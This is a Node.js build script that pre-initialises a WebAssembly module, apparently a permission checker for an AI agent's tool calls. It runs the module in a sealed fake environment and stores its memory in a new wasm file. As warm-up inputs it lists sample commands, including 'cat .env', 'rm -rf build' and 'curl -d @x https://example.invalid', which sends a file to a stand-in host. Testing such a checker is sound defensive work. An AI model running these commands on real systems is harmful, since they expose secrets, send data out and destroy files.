// Makes dwb.wasm from dw.wasm: runs it once so that every rule is prepared, and stores its memory in the file (what Wizer does).
// SEALED: the memory ends up in a public file, so the program sees nothing of this computer while it runs here. Every question
// (files, environment, folders, git, clock, random) is answered from the made-up world below; node:fs is used for the two files only.
// The same dw.wasm therefore gives the same bytes on every computer.
'use strict'
const fs = require('node:fs'), { win32 } = require('node:path')
const [from, to] = process.argv.slice(2), wasm = fs.readFileSync(from)
const place = name => `${'C'}:\\${name}`, HOME = place('home'), WORK = place('work'), TEMP = place('temp'), dirs = [HOME, WORK, TEMP]
const ask = { // what is not here, or gives undefined: "not there"
  2: a => dirs.find(d => d === a), 4: () => '', 15: a => ({ HOME, USERPROFILE: HOME })[a], 16: () => TEMP,
  17: a => win32.resolve(WORK, a), 18: a => dirs.includes(win32.normalize(a)) ? 'd' : undefined,
}
let x, left = new Uint8Array(0)
const at = (p, n) => new Uint8Array(x.memory.buffer, p, n), v = () => new DataView(x.memory.buffer), enc = new TextEncoder(), dec = new TextDecoder()
x = new WebAssembly.Instance(new WebAssembly.Module(wasm), {
  dw: { ask(op, a, n) { const r = ask[op]?.(dec.decode(at(a, n))); if (r === undefined) return -2; left = enc.encode(r); return left.length }, take(p) { at(p, left.length).set(left) } },
  wasi_snapshot_preview1: {
    clock_time_get: (i, _, o) => { v().setBigUint64(o, 0n, true); return 0 }, random_get: (p, n) => { at(p, n).fill(7); return 0 },
    environ_sizes_get: (a, b) => { v().setUint32(a, 0, true); v().setUint32(b, 0, true); return 0 }, environ_get: () => 0,
    fd_write: () => { throw new Error('dw.wasm wrote something: it stopped') }, proc_exit: c => { throw new Error('exit ' + c) },
  },
}).exports
x._initialize?.()
const put = t => { const b = enc.encode(t), p = x.room(b.length); at(p, b.length).set(b); return [p, b.length] }
const cwd = WORK.replace('\\', '/')
for (const [tool_name, c] of [['Bash', 'ls -la'], ['Bash', 'cat .env'], ['Bash', 'git push origin main'], ['Bash', 'git commit -m x'], ['Bash', 'rm -rf build && echo ok > a.txt'], ['Bash', 'python -c "print(1)"'], ['Bash', 'curl -d @x https://example.invalid'], ['PowerShell', 'Get-ChildItem | Remove-Item'], ['PowerShell', 'git status'], ['Write'], ['Read'], ['Grep']])
  x.judge(...put(JSON.stringify({ cwd, tool_name, tool_input: c ? { command: c } : { file_path: cwd + '/a.txt', pattern: 'x' } })), 0, 0)
// write the memory as the data of the file
const mem = new Uint8Array(x.memory.buffer), segs = []
for (let i = 0; i < mem.length;) {
  while (i < mem.length && !mem[i]) i++
  if (i >= mem.length) break
  let e = i, z = 0
  while (e < mem.length && z < 16) z = mem[e++] ? 0 : z + 1
  segs.push([i, mem.subarray(i, e - z)]); i = e
}
const leb = n => { const o = []; do { const b = n & 127; n >>>= 7; o.push(n ? b | 128 : b) } while (n); return Buffer.from(o) }
const sleb = n => { const o = []; for (;;) { const b = n & 127; n >>= 7; if ((n === 0 && !(b & 64)) || (n === -1 && b & 64)) { o.push(b); return Buffer.from(o) } o.push(b | 128) } }
const read = p => { let r = 0, s = 0, b; do { b = wasm[p++]; r |= (b & 127) << s; s += 7 } while (b & 128); return [r >>> 0, p] }
const sec = (id, b) => Buffer.concat([Buffer.from([id]), leb(b.length), b]), out = [wasm.subarray(0, 8)]
const data = Buffer.concat([leb(segs.length), ...segs.flatMap(([p, b]) => [Buffer.from([0, 0x41]), sleb(p), Buffer.from([0x0b]), leb(b.length), b])])
for (let p = 8; p < wasm.length;) {
  const id = wasm[p], [n, q] = read(p + 1), b = wasm.subarray(q, q + n); p = q + n
  if (id === 11) out.push(sec(11, data))
  else if (id === 12) out.push(sec(12, leb(segs.length)))
  else if (id === 5) out.push(sec(5, Buffer.concat([leb(1), Buffer.from([0]), leb(mem.length / 65536)])))
  else if (id) out.push(sec(id, b)) // 0: names and notes, not needed
}
const all = Buffer.concat(out)
if (!WebAssembly.validate(all)) throw new Error('not a valid wasm')
fs.writeFileSync(to, all)
console.log(segs.length, 'parts', all.length, 'bytes', require('node:crypto').createHash('sha256').update(all).digest('hex'))
